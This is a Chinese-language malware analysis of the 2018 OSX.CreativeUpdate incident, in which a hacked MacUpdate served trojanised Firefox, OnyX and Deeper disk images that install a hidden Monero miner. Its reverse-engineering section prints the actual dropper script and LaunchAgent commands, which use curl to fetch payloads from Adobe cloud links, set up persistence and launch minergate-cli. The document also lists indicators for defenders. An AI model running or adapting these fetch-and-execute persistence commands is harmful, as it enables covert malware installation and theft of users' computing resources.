# [事件] OSX.CreativeUpdate劫持知名软件站替换Firefox与OnyX磁盘映像诱导拖入运行掩护后台挖矿案

* **攻击类型**：高危权限诱导 · 知名软件分发站供应链劫持与仿冒 CDN 投毒 + 常规 DMG 拖放向导诱骗与正版应用诱饵掩护后台挖矿（OSX.CreativeUpdate / OSX.CreativeUpdater）
* **活跃时间与地区**：2018 年 1 月 23 日（仿冒域名注册）至 2018 年 2 月 1–2 日（MacUpdate 入侵与爆发，SentinelOne 研究员 Arnaud Abbati 与 Malwarebytes 披露）· 全球 macOS 软件下载用户群体 · 同一老牌聚合站此前亦曾被用于分发 `OSX.Eleanor`（2016 年）及捆绑广告软件（2015 年）
* **涉事软件与样本**：
  * **被劫持分发的正版软件名义**：`Firefox`（`58.0.2`）、`OnyX`、`Deeper`（后两款为 Titanium Software 正规系统维护工具，正版官网 `titanium-software.fr`）
  * **恶意家族**：`OSX.CreativeUpdate`（Malwarebytes 检测名 `OSX.CreativeUpdater`，外层采用脚本打包工具 `Platypus` 封装；内部挖矿组件基于 `minergate-cli`）
  * **仿冒分发域名与载荷托管地址**：
    * 仿冒 Titanium Software 域名：`titaniumsoftware.org`（注册于 2018 年 1 月 23 日，注册人信息隐藏，用于替换 `OnyX` 与 `Deeper` 下载链接）
    * 仿冒 Mozilla CDN 域名：`download-installer.cdn-mozilla.net`（以 `cdn-mozilla.net` 仿冒官方 `mozilla.net` 分发恶意 `Firefox` 安装包）
    * 二阶段载荷托管（滥用 Adobe 合法云分享链接）：`https://public.adobecc.com/files/1U14RSV3MVAHBMEGVS4LZ42AFNYEFF?content_disposition=attachment`（`mdworker.zip`）、`https://public.adobecc.com/files/1UJET2WD0VPD5SD0CRLX0EH2UIEEFF?content_disposition=attachment`（`MacOS.plist`）
    * 矿池与矿工账号：`minergate.com`，挖矿登录邮箱参数 `walker18@protonmail.ch`（挖掘 Monero 门罗币）
  * **高危持久化路径**：`~/Library/mdworker/`（隐藏的个人资源库目录）、`~/Library/mdworker/sysmdworker`、`~/Library/LaunchAgents/MacOSupdate.plist`、`~/Library/LaunchAgents/MacOS.plist`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：入侵知名软件聚合站篡改下载链接指向仿冒 CDN

* **行为序列与强迫交互**：
  1. 2018 年 2 月 1 日前后，攻击者入侵老牌 Mac 第三方软件聚合下载站 MacUpdate（事后网站编辑 `Jess-MacUpdate` 于 2018 年 2 月 2 日在受影响软件页面评论区发布致歉声明，承认因自身被黑客蒙骗导致 2 月 1 日起分发的 `Firefox 58.0.2`、`OnyX` 与 `Deeper` 遭到木马替换，与软件原作者无关）。
  2. 攻击者将原本指向正版官网的下载按钮篡改为高度逼真的仿冒域名链接：针对 `OnyX` 与 `Deeper`（正版为 `titanium-software.fr`）指向提前于 1 月 23 日注册的 `titaniumsoftware.org`；针对 `Firefox` 则指向以假乱真的 `download-installer.cdn-mozilla.net`（利用 `cdn-mozilla.net` 混淆正版 `mozilla.net`）。
* **真实诱骗原话 / 界面文案**：原文未披露受篡改下载页的额外诱导文案（系直接替换知名站点官方下载入口 URL）。

![阶段 1 实景（报告原图）：MacUpdate 编辑 Jess-MacUpdate 于 2018 年 2 月 2 日在评论区发布的事件致歉与受影响软件清理指引](../../assets/report_screenshots/p1_perm/www-malwarebytes-com-bb8cdac595_ebd0fb89.png)

#### 阶段 2：分发逼真 DMG 磁盘映像按常规向导诱导拖入 Applications

* **行为序列与强迫交互**：
  1. 受害者从被劫持的链接下载 `.dmg` 磁盘映像文件并双击挂载。
  2. 挂载窗口的外观与提示风格高度还原正版软件，按 macOS 最常见的标准安装交互向导提示用户将应用图标拖入 `Applications`（应用程序）文件夹完成安装，毫无违和感。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（常规 DMG 拖入安装向导）】**
> * 原文指出恶意 `.dmg` 磁盘映像外观极具迷惑性，均像正版软件的 `.dmg` 安装包一样要求用户将应用程序拖入 `Applications` 文件夹（"In each case, the user is asked to drag the app into the Applications folder, as would the original, non-malicious .dmg files for those apps."）。

#### 阶段 3：双击启动正版诱饵应用掩护释放载荷（含跨系统/错配失效暴露）

* **行为序列与强迫交互**：
  1. 受害者双击安装后的 `Firefox`、`OnyX` 或 `Deeper` 应用时，真正启动的是由 `Platypus` 工具将 Shell 脚本打包成 macOS 应用外壳的恶意包装器（例如 `Deeper.app/Contents/MacOS/Deeperd` 及其执行脚本 `Resources/script`）。
  2. 为稳住用户不生疑，脚本第一时间尝试调用 `open` 启动预先打包在 `Resources/` 目录内的正版“诱饵应用”（decoy app），制造软件正常打开的假象；若检测到 `~/Library/mdworker/mdworker` 已安装，则直接静默退出外层包装进程 `Deeperd`。
  3. 然而攻击者在打包诱饵时出现两处疏漏导致部分环境下“无界面静默失灵”：恶意 `OnyX` 外壳可在 OS X 10.7 及以上运行，但其内嵌的正版 `OnyX` 诱饵要求 macOS 10.13，导致 10.7–10.12 用户双击后后台运行木马但前台毫无窗口弹出；而在 `Deeper.app` 样本中，攻击者甚至错将 `OnyX` 放进了 `Resources/` 当作诱饵（导致脚本执行 `open Deeper.app` 失败）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段弹窗话术（通过启动内嵌正版 `Firefox` / `OnyX` 主界面实现交互掩护）。

![阶段 3 实景（报告原图）：恶意 Deeper.app 包内 Contents 结构显示 Platypus 包装二进制 Deeperd、脚本 script 及误塞入的正版 OnyX 诱饵](../../assets/report_screenshots/p1_perm/www-malwarebytes-com-bb8cdac595_8755fe08.png)

#### 阶段 4：滥用 Adobe 合法云托管拉取矿机持久化挖掘门罗币

* **行为序列与强迫交互**：
  1. 若终端尚未感染，外壳脚本 `script` 立即在后台通过 `curl` 从 Adobe 合法文件分享域 `public.adobecc.com` 下载压缩包 `~/Library/mdworker.zip` 并解压至默认隐藏的用户资源库 `~/Library/` 下，大多数普通用户难以察觉新增的 `mdworker` 目录。
  2. 脚本随后将 `~/Library/mdworker/MacOSupdate.plist` 移入 `~/Library/LaunchAgents/`，延迟 `300` 秒后调用 `launchctl load -w` 加载，并删除压缩包且 `killall Deeperd` 清理外层痕迹。
  3. `MacOSupdate.plist` 运行后，会先卸载并删除旧的 `~/Library/LaunchAgents/MacOS.plist`，再从 `public.adobecc.com` 拉取最新版的 `MacOS.plist` 注册加载并执行 `~/Library/mdworker/mdworker`，实现矿机配置的远程替换更新。
  4. 最终由 `MacOS.plist` 后台拉起 `~/Library/mdworker/sysmdworker`（实为 `minergate-cli` 命令行矿机），携带参数 `-user walker18@protonmail.ch -xmr` 持续连接 `minergate.com`，长期占用终端 CPU 算力挖掘门罗币。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **Platypus 封装应用包内 `Resources/script` 投递脚本**：
  * 负责拉起诱饵、判断是否重复感染、从 `public.adobecc.com` 拉取载荷、延迟 300 秒注册自启并销毁自身外层进程：

```bash
open Deeper.app
if [ -f ~/Library/mdworker/mdworker ]; then
  killall Deeperd
else
  nohup curl -o ~/Library/mdworker.zip https://public.adobecc.com/files/1U14RSV3MVAHBMEGVS4LZ42AFNYEFF?content_disposition=attachment && unzip -o ~/Library/mdworker.zip -d ~/Library && mkdir -p ~/Library/LaunchAgents && mv ~/Library/mdworker/MacOSupdate.plist ~/Library/LaunchAgents && sleep 300 && launchctl load -w ~/Library/LaunchAgents/MacOSupdate.plist && rm -rf ~/Library/mdworker.zip && killall Deeperd &
fi
```

* **双 LaunchAgent 级联更新与门罗币挖矿启动命令**：
  * 一级更新代理 `~/Library/LaunchAgents/MacOSupdate.plist`（`RunAtLoad`）：

```text
Label: MacOSupdate
RunAtLoad: true
ProgramArguments:
  sh -c "launchctl unload -w ~/Library/LaunchAgents/MacOS.plist && rm -rf ~/Library/LaunchAgents/MacOS.plist && curl -o ~/Library/LaunchAgents/MacOS.plist https://public.adobecc.com/files/1UJET2WD0VPD5SD0CRLX0EH2UIEEFF?content_disposition=attachment && launchctl load -w ~/Library/LaunchAgents/MacOS.plist && ~/Library/mdworker/mdworker"
```

  * 二级挖矿守护代理 `~/Library/LaunchAgents/MacOS.plist` 启动命令行：

```bash
sh -c ~/Library/mdworker/sysmdworker -user walker18@protonmail.ch -xmr
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [New Mac cryptominer OSX.CreativeUpdate distributed via a MacUpdate hack](https://www.malwarebytes.com/blog/news/2018/02/new-mac-cryptominer-distributed-via-a-macupdate-hack)
